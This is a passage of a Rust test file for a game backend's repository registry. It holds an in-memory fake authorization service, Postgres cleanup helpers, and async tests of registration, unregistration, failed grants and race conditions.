/// `AuthzWrite` + `AuthzQuery` over in-memory grants: `global` per principal, `on` per principal
/// and resource, each principal keyed by [`who`]. `resources_for` answers `All` when the player's global actions hold the
/// action, else pages `only` with the index as the cursor.
struct FakeAuthz {
    pool: PgPool,
    global: Mutex<HashMap<String, Vec<String>>>,
    on: Mutex<HashMap<(String, String), Vec<String>>>,
    only: Mutex<Vec<String>>,
    grant_fails: Mutex<Option<Error>>,
    drop_fails: Mutex<Option<Error>>,
    /// Set: `resources_for` answers it for every page after the first.
    page_fails: Mutex<Option<Error>>,
    down: AtomicBool,
    /// Set: the first `grant_creator` notifies the first and waits for the second; later ones
    /// pass.
    gate: Mutex<Option<(Arc<Notify>, Arc<Notify>)>>,
    calls: Mutex<Vec<Call>>,
}

impl FakeAuthz {
    fn new(pool: &PgPool) -> FakeAuthz {
        FakeAuthz {
            pool: pool.clone(),
            global: Mutex::new(HashMap::new()),
            on: Mutex::new(HashMap::new()),
            only: Mutex::new(Vec::new()),
            grant_fails: Mutex::new(None),
            drop_fails: Mutex::new(None),
            page_fails: Mutex::new(None),
            down: AtomicBool::new(false),
            gate: Mutex::new(None),
            calls: Mutex::new(Vec::new()),
        }
    }

    fn holds_globally(&self, player: &str, actions: &[&str]) {
        let actions = actions.iter().map(|action| action.to_string()).collect();
        self.global.lock().unwrap().insert(player.into(), actions);
    }

    fn holds_on(&self, player: &str, id: &RepositoryId, actions: &[&str]) {
        let actions = actions.iter().map(|action| action.to_string()).collect();
        self.on.lock().unwrap().insert((player.into(), to_hex(id)), actions);
    }

    fn calls(&self) -> Vec<Call> {
        self.calls.lock().unwrap().clone()
    }

    fn grants(&self) -> Vec<Call> {
        self.calls().into_iter().filter(|call| matches!(call, Call::GrantCreator(..))).collect()
    }

    fn drops(&self) -> Vec<Call> {
        self.calls().into_iter().filter(|call| matches!(call, Call::Drop(..))).collect()
    }

    fn record(&self, call: Call) -> Result<(), Error> {
        self.calls.lock().unwrap().push(call);
        if self.down.load(Ordering::SeqCst) {
            return Err(Error::unavailable("authz unreachable"));
        }
        Ok(())
    }

    async fn has_row(&self, resource: &str) -> bool {
        let Some(id) = from_hex(resource) else { return false };
        stored_name(&self.pool, &id).await.is_some()
    }
}

#[async_trait]
impl AuthzWrite for FakeAuthz {
    async fn grant(&self, _: String, _: String, _: Principal, _: String) -> Result<(), Error> {
        unreachable!("the registry grants only the creator role")
    }

    async fn revoke(&self, _: String, _: String, _: Principal) -> Result<(), Error> {
        unreachable!("the registry revokes nothing")
    }

    async fn grant_checked(
        &self,
        _: String,
        _: String,
        _: Principal,
        _: Option<String>,
        _: String,
        _: Option<String>,
    ) -> Result<(), Error> {
        unreachable!("the registry writes no checked grant")
    }

    async fn revoke_checked(&self, _: String, _: String, _: Principal, _: String, _: Option<String>) -> Result<(), Error> {
        unreachable!("the registry revokes nothing")
    }

    async fn grant_global_checked(&self, _: String, _: Principal, _: Option<String>, _: String) -> Result<(), Error> {
        unreachable!("these fakes write no global role")
    }

    async fn revoke_global_checked(&self, _: String, _: Principal, _: String) -> Result<(), Error> {
        unreachable!("these fakes write no global role")
    }

    async fn grant_creator(&self, kind: String, resource: String, principal: Principal) -> Result<(), Error> {
        assert_eq!(kind, KIND);
        let gate = self.gate.lock().unwrap().take();
        if let Some((entered, release)) = gate {
            entered.notify_one();
            release.notified().await;
        }
        let row = self.has_row(&resource).await;
        self.record(Call::GrantCreator(resource.clone(), who(&principal), row))?;
        if let Some(e) = self.grant_fails.lock().unwrap().clone() {
            return Err(e);
        }
        self.on.lock().unwrap().insert((who(&principal), resource), lore_actions());
        Ok(())
    }

    async fn drop_resource(&self, kind: String, resource: String) -> Result<(), Error> {
        assert_eq!(kind, KIND);
        let row = self.has_row(&resource).await;
        self.record(Call::Drop(resource.clone(), row))?;
        if let Some(e) = self.drop_fails.lock().unwrap().clone() {
            return Err(e);
        }
        self.on.lock().unwrap().retain(|(_, held), _| *held != resource);
        Ok(())
    }
}

#[async_trait]
impl AuthzQuery for FakeAuthz {
    async fn actions(&self, principal: Principal, kind: String, resource: Option<String>) -> Result<Actions, Error> {
        assert_eq!(kind, KIND);
        self.record(Call::Actions(who(&principal), resource.clone()))?;
        let global = self.global.lock().unwrap().get(&who(&principal)).cloned().unwrap_or_default();
        let on = match resource {
            Some(resource) => self.on.lock().unwrap().get(&(who(&principal), resource)).cloned().unwrap_or_default(),
            None => Vec::new(),
        };
        Ok(Actions { global, resource: on })
    }

    async fn resources_for(
        &self,
        principal: Principal,
        kind: String,
        action: String,
        cursor: Option<String>,
        limit: u32,
    ) -> Result<Resources, Error> {
        assert_eq!((kind.as_str(), action.as_str()), (KIND, "read"));
        self.record(Call::ResourcesFor(cursor.clone(), limit))?;
        if cursor.is_some() {
            if let Some(e) = self.page_fails.lock().unwrap().clone() {
                return Err(e);
            }
        }
        let global = self.global.lock().unwrap().get(&who(&principal)).cloned().unwrap_or_default();
        if global.contains(&action) {
            return Ok(Resources::All);
        }
        let only = self.only.lock().unwrap().clone();
        let start: usize = cursor.map(|c| c.parse().unwrap()).unwrap_or(0);
        let end = (start + limit as usize).min(only.len());
        Ok(Resources::Only {
            resources: only[start..end].to_vec(),
            next: (end < only.len()).then(|| end.to_string()),
        })
    }

    /// Everyone holding actions on `resource`, each as a player keyed by [`who`].
    async fn holders(&self, kind: String, resource: String, _: Option<String>, limit: u32) -> Result<HoldersPage, Error> {
        assert_eq!(kind, KIND);
        self.record(Call::Holders(resource.clone()))?;
        let holders = self
            .on
            .lock()
            .unwrap()
            .iter()
            .filter(|((_, held), actions)| *held == resource && !actions.is_empty())
            .take(limit as usize)
            .map(|((key, _), _)| Holder {
                principal: player(key),
                role: OWNER.into(),
                global: false,
            })
            .collect();
        Ok(HoldersPage { holders, next: None })
    }

    async fn roles(&self, _: String) -> Result<Vec<RoleInfo>, Error> {
        unreachable!("the registry lists no roles")
    }

    async fn holders_of_kind(&self, _: String, _: Option<String>, _: u32) -> Result<HoldersPage, Error> {
        unreachable!("the registry asks for no holders of the kind")
    }

    async fn global_role(&self, _: Principal, _: String) -> Result<Option<String>, Error> {
        unreachable!("these fakes ask for no global role")
    }

    async fn grants_of(
        &self,
        _: Principal,
        _: String,
        _: Option<String>,
        _: u32,
    ) -> Result<authzapi::GrantsPage, Error> {
        unreachable!("the registry asks for no grants of a principal")
    }

    async fn resource_access(&self, _: Principal, _: String) -> Result<ResourceAccess, Error> {
        unreachable!("the registry asks for no resource access")
    }

    async fn audience_access(&self, _: Principal, _: String) -> Result<ResourceAccess, Error> {
        unreachable!("the registry asks for no audience access")
    }
}

fn player(id: &str) -> Principal {
    Principal {
        kind: PrincipalKind::User,
        id: id.into(),
    }
}

fn client(id: &str) -> Principal {
    Principal {
        kind: PrincipalKind::Client,
        id: id.into(),
    }
}

/// The fake's key for `principal`: a player by its id, a client as `client <id>`, so a grant
/// made to one kind is never found for the other.
fn who(principal: &Principal) -> String {
    match principal.kind {
        PrincipalKind::User => principal.id.clone(),
        PrincipalKind::Client => format!("client {}", principal.id),
    }
}

/// A migrated pool, the authz double and the registry over both and a real durable plane, so
/// an emitted event is a real `asyncevents.events` row; `None` without a local Postgres.
async fn registry(gate: Option<(Arc<Notify>, Arc<Notify>)>) -> Option<(PgPool, Arc<FakeAuthz>, Service)> {
    let pool = test_pool().await?;
    let dsn = std::env::var("DATABASE_URL")
        .unwrap_or_else(|_| "postgres://gamebackend:gamebackend@localhost:5432/gamebackend?sslmode=disable".into());
    asyncevents::Plane::new(pool.clone(), dsn).unwrap().migrate().await.unwrap();
    Lore::with_env(login_env()).migrate(&Context::with_db(pool.clone())).await.unwrap();
    let transport = asyncevents::testing::transport(pool.clone());
    let ctx = Context::with_db_and_transport(pool.clone(), transport.handle());
    let mut fake = FakeAuthz::new(&pool);
    fake.gate = Mutex::new(gate);
    let fake = Arc::new(fake);
    let svc = Service::new(pool.clone(), ctx.bus().clone(), fake.clone(), fake.clone());
    Some((pool, fake, svc))
}

/// The `lore.repository_changed` events of `id`, oldest first, as `(change, name, by)`, after
/// asserting that `lore.events` holds the same events with `by` as their actor.
async fn changes(pool: &PgPool, id: &RepositoryId) -> Vec<(String, String, String)> {
    let payloads: Vec<serde_json::Value> = sqlx::query_scalar(
        "SELECT payload FROM asyncevents.events WHERE topic = $1 AND payload->>'repository' = $2 ORDER BY tie_breaker",
    )
    .bind(loreevents::REPOSITORY_CHANGED.topic())
    .bind(to_hex(id))
    .fetch_all(pool)
    .await
    .unwrap();
    let rows: Vec<(serde_json::Value, Option<String>)> =
        sqlx::query_as("SELECT summary, actor FROM lore.events WHERE topic = $1 AND repository = $2 ORDER BY id")
            .bind(loreevents::REPOSITORY_CHANGED.topic())
            .bind(&id[..])
            .fetch_all(pool)
            .await
            .unwrap();
    let want: Vec<(serde_json::Value, Option<String>)> = payloads
        .iter()
        .map(|payload| (payload.clone(), payload["by"].as_str().map(str::to_owned)))
        .collect();
    assert_eq!(rows, want, "lore.events holds exactly the emitted changes");
    payloads
        .into_iter()
        .map(|payload| {
            let changed: loreevents::RepositoryChanged = serde_json::from_value(payload).unwrap();
            (changed.change, changed.name, changed.by)
        })
        .collect()
}

fn change(change: &str, name: &str, by: &str) -> (String, String, String) {
    (change.into(), name.into(), by.into())
}

/// A random repository id, never registered before.
async fn fresh_id(pool: &PgPool) -> RepositoryId {
    let id: Vec<u8> = sqlx::query_scalar("SELECT decode(md5(random()::text || clock_timestamp()::text), 'hex')")
        .fetch_one(pool)
        .await
        .unwrap();
    id.try_into().unwrap()
}

async fn stored_name(pool: &PgPool, id: &RepositoryId) -> Option<String> {
    sqlx::query_scalar("SELECT name FROM lore.repositories WHERE id = $1")
        .bind(&id[..])
        .fetch_optional(pool)
        .await
        .unwrap()
}

/// A granted repository named `repo`, deleted when `rows` drops.
async fn insert_row(rows: &Inserted, id: &RepositoryId) {
    rows.insert(id, "repo", true).await;
}

/// A repository named `alpha` that `registered_by` inserted and never marked granted, as a
/// register that stopped between the insert and the mark leaves it; deleted when `rows` drops.
async fn insert_pending(rows: &Inserted, id: &RepositoryId, registered_by: &str) {
    rows.own(&[*id]);
    sqlx::query("INSERT INTO lore.repositories (id, name, registered_by) VALUES ($1, 'alpha', $2)")
        .bind(&id[..])
        .bind(registered_by)
        .execute(&rows.pool)
        .await
        .unwrap();
}

async fn granted(pool: &PgPool, id: &RepositoryId) -> Option<bool> {
    sqlx::query_scalar("SELECT granted FROM lore.repositories WHERE id = $1")
        .bind(&id[..])
        .fetch_optional(pool)
        .await
        .unwrap()
}

/// Deletes the rows of `ids` (their state cascades), their intents, their `lore.events` rows and
/// every `lore.*` durable event of them.
async fn forget(pool: &PgPool, ids: &[RepositoryId]) {
    let hex: Vec<String> = ids.iter().map(|id| to_hex(id)).collect();
    let ids: Vec<Vec<u8>> = ids.iter().map(|id| id.to_vec()).collect();
    sqlx::query("DELETE FROM lore.repositories WHERE id = ANY($1)")
        .bind(&ids)
        .execute(pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM lore.repository_intents WHERE repository_id = ANY($1)")
        .bind(&ids)
        .execute(pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM lore.events WHERE repository = ANY($1)")
        .bind(&ids)
        .execute(pool)
        .await
        .unwrap();
    sqlx::query("DELETE FROM asyncevents.events WHERE topic LIKE 'lore.%' AND payload->>'repository' = ANY($1)")
        .bind(hex)
        .execute(pool)
        .await
        .unwrap();
}

/// How long the drop of [`Inserted`] waits for its delete; a row lock a test still holds fails
/// the test past it instead of hanging it.
const FORGET_WITHIN: Duration = Duration::from_secs(30);

/// The repositories a test made, [`forget`]-ed when it ends, passed or failed, so no row
/// outlives the test in the shared database for a later fleet's bridge to follow. Every test that
/// inserts a `lore.repositories` row, or has the service create one, owns its id here.
struct Inserted {
    pool: PgPool,
    ids: std::sync::Mutex<Vec<RepositoryId>>,
}

impl Inserted {
    fn new(pool: &PgPool) -> Self {
        Self { pool: pool.clone(), ids: Default::default() }
    }

    /// A fresh id this guard owns, for a row the test or the service under test inserts.
    async fn fresh(&self) -> RepositoryId {
        let id = fresh_id(&self.pool).await;
        self.own(&[id]);
        id
    }

    /// Owns `ids`, rows the service under test creates under ids the test did not draw here.
    fn own(&self, ids: &[RepositoryId]) {
        self.ids.lock().unwrap().extend_from_slice(ids);
    }

    /// The row `id` named `name`, registered by `p0`, granted or pending.
    async fn insert(&self, id: &RepositoryId, name: &str, granted: bool) {
        self.own(&[*id]);
        sqlx::query("INSERT INTO lore.repositories (id, name, registered_by, granted) VALUES ($1, $2, 'p0', $3)")
            .bind(&id[..])
            .bind(name)
            .bind(granted)
            .execute(&self.pool)
            .await
            .unwrap();
    }
}

impl Drop for Inserted {
    /// The test's runtime is blocked in this drop and the pool's connections belong to it, so
    /// the delete runs on a thread and a connection of its own, bounded by [`FORGET_WITHIN`].
    fn drop(&mut self) {
        let ids = std::mem::take(self.ids.get_mut().unwrap_or_else(std::sync::PoisonError::into_inner));
        if ids.is_empty() {
            return;
        }
        let deleted = std::thread::spawn(move || {
            let runtime = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
            runtime.block_on(async {
                let forgot = tokio::time::timeout(FORGET_WITHIN, async {
                    let pool = sqlx::postgres::PgPoolOptions::new().max_connections(1).connect(&testdb::dsn()).await.unwrap();
                    forget(&pool, &ids).await;
                    pool.close().await;
                });
                forgot.await.expect("the test's repository rows were not deleted in time; a row lock is still held");
            });
        })
        .join();
        if deleted.is_err() && !std::thread::panicking() {
            panic!("the test's repository rows were not deleted");
        }
    }
}

fn assert_error(result: Result<impl std::fmt::Debug, Error>, status: Status, msg: &str) {
    let e = result.expect_err("an error");
    assert_eq!((e.status, e.msg.as_str()), (status, msg));
}

fn names(actions: &[&str]) -> Vec<String> {
    actions.iter().map(|action| action.to_string()).collect()
}

#[tokio::test]
async fn register_refuses_without_create_repo() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &["read", "owner"]);
    let id = inserted.fresh().await;

    assert_error(svc.register(player("p1"), id.to_vec(), "alpha".into()).await, Status::Forbidden, MAY_NOT_REGISTER);
    assert_eq!(stored_name(&pool, &id).await, None, "no row");
    assert_eq!(fake.calls(), vec![Call::Actions("p1".into(), None)], "no grant");
}

#[tokio::test]
async fn register_inserts_then_grants_and_a_repeat_grants_nothing() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    fake.holds_globally("p2", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"));
    assert_eq!(granted(&pool, &id).await, Some(true), "marked granted after the grant");
    let granted = vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)];
    assert_eq!(fake.grants(), granted, "one creator grant, made after the insert");
    let registered = vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")];
    assert_eq!(changes(&pool, &id).await, registered, "the mark emitted once");

    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    svc.register(player("p2"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants(), granted, "a same-name repeat grants nothing, whoever asks");

    let other = svc.register(player("p2"), id.to_vec(), "beta".into()).await;
    assert_error(other, Status::Conflict, REGISTERED_ELSEWHERE);
    assert_eq!(fake.grants(), granted, "another name grants nothing");
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"));
    assert_eq!(changes(&pool, &id).await, registered, "a repeat or a conflict emits nothing");
}

#[tokio::test]
async fn a_failed_grant_deletes_the_row_and_answers_its_error() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    for failure in [Error::unavailable("authz unreachable"), Error::conflict(RESOURCE_DROPPED)] {
        let id = inserted.fresh().await;
        *fake.grant_fails.lock().unwrap() = Some(failure.clone());

        let answer = svc.register(player("p1"), id.to_vec(), "alpha".into()).await;
        assert_error(answer, failure.status, &failure.msg);
        assert!(fake.grants().contains(&Call::GrantCreator(to_hex(&id), "p1".into(), true)), "the grant ran after the insert");
        assert_eq!(stored_name(&pool, &id).await, None, "the row this call inserted is gone");
        assert_eq!(changes(&pool, &id).await, vec![], "a failed grant emits nothing");
    }
}

#[tokio::test]
async fn a_register_whose_caller_goes_away_still_grants() {
    let (entered, release) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let Some((pool, fake, svc)) = registry(Some((entered.clone(), release.clone()))).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    tokio::select! {
        _ = svc.register(player("p1"), id.to_vec(), "alpha".into()) => panic!("the grant is held"),
        _ = entered.notified() => {}
    }
    // The register future is dropped here, between the insert and the grant.
    release.notify_one();
    for _ in 0..1000 {
        if !fake.grants().is_empty() {
            break;
        }
        tokio::task::yield_now().await;
    }
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)]);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"));
    // The spawned register marks the row on this runtime, which the drop of `inserted` blocks.
    for _ in 0..1000 {
        if granted(&pool, &id).await == Some(true) {
            break;
        }
    }
    assert_eq!(granted(&pool, &id).await, Some(true), "the register ran to its mark");
}

/// Starts `register` and returns it once its first creator grant is held at the gate.
async fn held_at_the_grant<'a>(
    svc: &'a Service,
    entered: &Notify,
    caller: &str,
    id: &RepositoryId,
) -> Pin<Box<dyn Future<Output = Result<(), Error>> + 'a>> {
    let mut register = Box::pin(svc.register(player(caller), id.to_vec(), "alpha".into()));
    tokio::select! {
        _ = &mut register => panic!("the grant is held"),
        _ = entered.notified() => {}
    }
    register
}

#[tokio::test]
async fn another_callers_repeat_waits_for_the_grant_and_a_failed_grant_leaves_no_row() {
    let (entered, release) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let Some((pool, fake, svc)) = registry(Some((entered.clone(), release.clone()))).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    fake.holds_globally("p2", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    let first = held_at_the_grant(&svc, &entered, "p1", &id).await;
    let repeat = svc.register(player("p2"), id.to_vec(), "alpha".into()).await;
    assert_error(repeat, Status::Unavailable, REGISTRATION_PENDING);
    assert_error(svc.unregister(player("p1"), id.to_vec()).await, Status::Unavailable, REGISTRATION_PENDING);
    assert!(fake.drops().is_empty(), "a pending row drops nothing");
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"), "a pending row stays");

    *fake.grant_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    release.notify_one();
    assert_error(first.await, Status::Unavailable, "authz unreachable");
    assert_eq!(stored_name(&pool, &id).await, None, "the winner's failed grant leaves no row");
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)], "only the winner asked for a grant");
}

#[tokio::test]
async fn the_inserting_callers_repeat_settles_a_failed_or_interrupted_grant() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    fake.holds_globally("p2", &[CREATE_REPO]);
    let grants_on = |id: &RepositoryId| {
        let resource = to_hex(id);
        fake.grants().into_iter().filter(|call| matches!(call, Call::GrantCreator(on, ..) if *on == resource)).count()
    };

    // Interrupted: the row is in, its grant never marked.
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p1").await;
    let other = svc.register(player("p2"), id.to_vec(), "alpha".into()).await;
    assert_error(other, Status::Unavailable, REGISTRATION_PENDING);
    *fake.grant_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    let failed = svc.register(player("p1"), id.to_vec(), "alpha".into()).await;
    assert_error(failed, Status::Unavailable, "authz unreachable");
    assert_eq!(granted(&pool, &id).await, Some(false), "a repeat's failed grant leaves the row pending");
    *fake.grant_fails.lock().unwrap() = None;
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(granted(&pool, &id).await, Some(true), "the repeat granted and marked the row");
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    svc.register(player("p2"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(grants_on(&id), 2, "the failed grant and the one that held, none after the mark");
    let registered = vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")];
    assert_eq!(changes(&pool, &id).await, registered, "only the mark that settled the grant emitted");
    assert!(fake.grants().iter().all(|call| matches!(call, Call::GrantCreator(_, by, _) if by == "p1")), "p2 is never granted");

    // Failed: the row went with the grant, so the repeat inserts and grants again.
    let id2 = inserted.fresh().await;
    *fake.grant_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    let failed = svc.register(player("p1"), id2.to_vec(), "alpha".into()).await;
    assert_error(failed, Status::Unavailable, "authz unreachable");
    *fake.grant_fails.lock().unwrap() = None;
    svc.register(player("p1"), id2.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(granted(&pool, &id2).await, Some(true));
    assert_eq!(grants_on(&id2), 2, "the failed grant and the one that held");
}

#[tokio::test]
async fn the_winners_undo_keeps_a_row_its_repeat_marked_granted() {
    let (entered, release) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let Some((pool, fake, svc)) = registry(Some((entered.clone(), release.clone()))).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    let first = held_at_the_grant(&svc, &entered, "p1", &id).await;
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(granted(&pool, &id).await, Some(true), "the repeat granted and marked the row");

    *fake.grant_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    release.notify_one();
    assert_error(first.await, Status::Unavailable, "authz unreachable");
    assert_eq!(granted(&pool, &id).await, Some(true), "the winner's undo keeps a granted row");
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")]);
}

/// Two marks of one row: the winner's grant is held while its repeat grants and marks, then the
/// winner's mark finds the row granted, answers Ok and emits nothing.
#[tokio::test]
async fn a_mark_that_finds_the_row_granted_emits_nothing() {
    let (entered, release) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let Some((pool, fake, svc)) = registry(Some((entered.clone(), release.clone()))).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    let first = held_at_the_grant(&svc, &entered, "p1", &id).await;
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    release.notify_one();
    first.await.unwrap();
    assert_eq!(granted(&pool, &id).await, Some(true));
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")], "one mark emitted");
}

#[tokio::test]
async fn a_repeat_whose_row_goes_before_the_mark_is_unavailable() {
    let (entered, release) = (Arc::new(Notify::new()), Arc::new(Notify::new()));
    let Some((pool, fake, svc)) = registry(Some((entered.clone(), release.clone()))).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p1").await;

    let repeat = held_at_the_grant(&svc, &entered, "p1", &id).await;
    forget(&pool, &[id]).await;
    release.notify_one();
    assert_error(repeat.await, Status::Unavailable, REGISTER_RACED);
    assert_eq!(stored_name(&pool, &id).await, None);
    assert_eq!(changes(&pool, &id).await, vec![], "a mark that finds no row emits nothing");
}

#[tokio::test]
async fn a_repeat_whose_grant_is_refused_removes_its_pending_row() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p1").await;
    let refused = Error::conflict(RESOURCE_DROPPED);
    *fake.grant_fails.lock().unwrap() = Some(refused.clone());

    let repeat = svc.register(player("p1"), id.to_vec(), "alpha".into()).await;
    assert_error(repeat, refused.status, &refused.msg);
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)], "the repeat asked once");
    assert_eq!(stored_name(&pool, &id).await, None, "a terminal grant error removes the pending row");
}

#[tokio::test]
async fn unregister_refuses_without_owner_then_deletes_and_drops() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    fake.holds_on("p2", &id, &["read", "write", "admin"]);

    assert_error(svc.unregister(player("p2"), id.to_vec()).await, Status::Forbidden, MAY_NOT_UNREGISTER);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"), "the row stays");
    assert!(fake.drops().is_empty(), "nothing dropped");
    let registered = change(loreevents::CHANGE_REGISTERED, "alpha", "p1");
    assert_eq!(changes(&pool, &id).await, vec![registered.clone()], "a refused unregister emits nothing");

    svc.unregister(player("p1"), id.to_vec()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await, None);
    assert_eq!(fake.drops(), vec![Call::Drop(to_hex(&id), false)], "dropped after the row went");
    let unregistered = change(loreevents::CHANGE_UNREGISTERED, "alpha", "p1");
    assert_eq!(changes(&pool, &id).await, vec![registered.clone(), unregistered.clone()], "the delete emitted once");
    svc.unregister(player("p1"), id.to_vec()).await.unwrap();
    assert_eq!(changes(&pool, &id).await, vec![registered, unregistered], "an unregister with no row emits nothing");

    // A global owner unregisters a repository it holds nothing on.
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;
    fake.holds_globally("p3", &["owner"]);
    svc.unregister(player("p3"), id.to_vec()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await, None);
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_UNREGISTERED, "repo", "p3")], "by the caller");
}

#[tokio::test]
async fn unregister_of_an_absent_row_is_ok_unless_held_and_the_creator_retries_a_failed_drop() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let absent = inserted.fresh().await;
    fake.holds_globally("p2", &["read", "write", "admin"]);
    svc.unregister(player("p2"), absent.to_vec()).await.unwrap();
    let asked = vec![Call::Actions("p2".into(), Some(to_hex(&absent))), Call::Holders(to_hex(&absent))];
    assert_eq!(fake.calls(), asked, "an id nobody holds is unknown: Ok, nothing dropped");

    fake.holds_globally("p2", &["owner"]);
    svc.unregister(player("p2"), absent.to_vec()).await.unwrap();
    assert_eq!(fake.drops(), vec![Call::Drop(to_hex(&absent), false)], "a global owner drops");

    fake.holds_globally("p1", &[CREATE_REPO]);
    let id = inserted.fresh().await;
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    *fake.drop_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    assert_error(svc.unregister(player("p1"), id.to_vec()).await, Status::Unavailable, "authz unreachable");
    assert_eq!(stored_name(&pool, &id).await, None, "the row went before the drop");

    *fake.drop_fails.lock().unwrap() = None;
    // The failed drop left the creator's grant on the resource: another caller may not finish it.
    assert_error(svc.unregister(player("p4"), id.to_vec()).await, Status::Forbidden, MAY_NOT_UNREGISTER);
    svc.unregister(player("p1"), id.to_vec()).await.unwrap();
    let dropped = Call::Drop(to_hex(&id), false);
    assert_eq!(fake.drops().iter().filter(|call| **call == dropped).count(), 2, "the retry drops again");
    svc.unregister(player("p1"), id.to_vec()).await.unwrap();
    svc.unregister(player("p4"), id.to_vec()).await.unwrap();
    assert_eq!(fake.drops().len(), 3, "an unregistered id nobody holds drops nothing more");
}

#[tokio::test]
async fn a_global_owner_removes_a_pending_row_and_drops_it() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p1").await;
    fake.holds_globally("p1", &[CREATE_REPO]);
    fake.holds_on("p1", &id, &["owner"]);
    fake.holds_globally("p2", &["read", "write", "admin"]);

    // Owner on the resource alone is not the operator exit.
    for caller in ["p1", "p2"] {
        assert_error(svc.unregister(player(caller), id.to_vec()).await, Status::Unavailable, REGISTRATION_PENDING);
        assert!(fake.calls().contains(&Call::Actions(caller.into(), None)), "global roles asked");
    }
    assert!(fake.drops().is_empty(), "nothing dropped");
    assert_eq!(granted(&pool, &id).await, Some(false), "the pending row stays");

    fake.holds_globally("p3", &["owner"]);
    svc.unregister(player("p3"), id.to_vec()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await, None, "the pending row is gone");
    assert_eq!(fake.drops(), vec![Call::Drop(to_hex(&id), false)], "dropped after the row went");
    assert_eq!(changes(&pool, &id).await, vec![], "a pending row was never announced, so its removal emits nothing");
}

#[tokio::test]
async fn an_owner_renames_and_each_rename_emits_one_renamed_event() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let (id, other) = (inserted.fresh().await, inserted.fresh().await);
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    svc.register(player("p1"), other.to_vec(), "delta".into()).await.unwrap();
    let registered = change(loreevents::CHANGE_REGISTERED, "alpha", "p1");

    svc.rename(player("p1"), id.to_vec(), "beta".into()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("beta"));
    let renamed = change(loreevents::CHANGE_RENAMED, "beta", "p1");
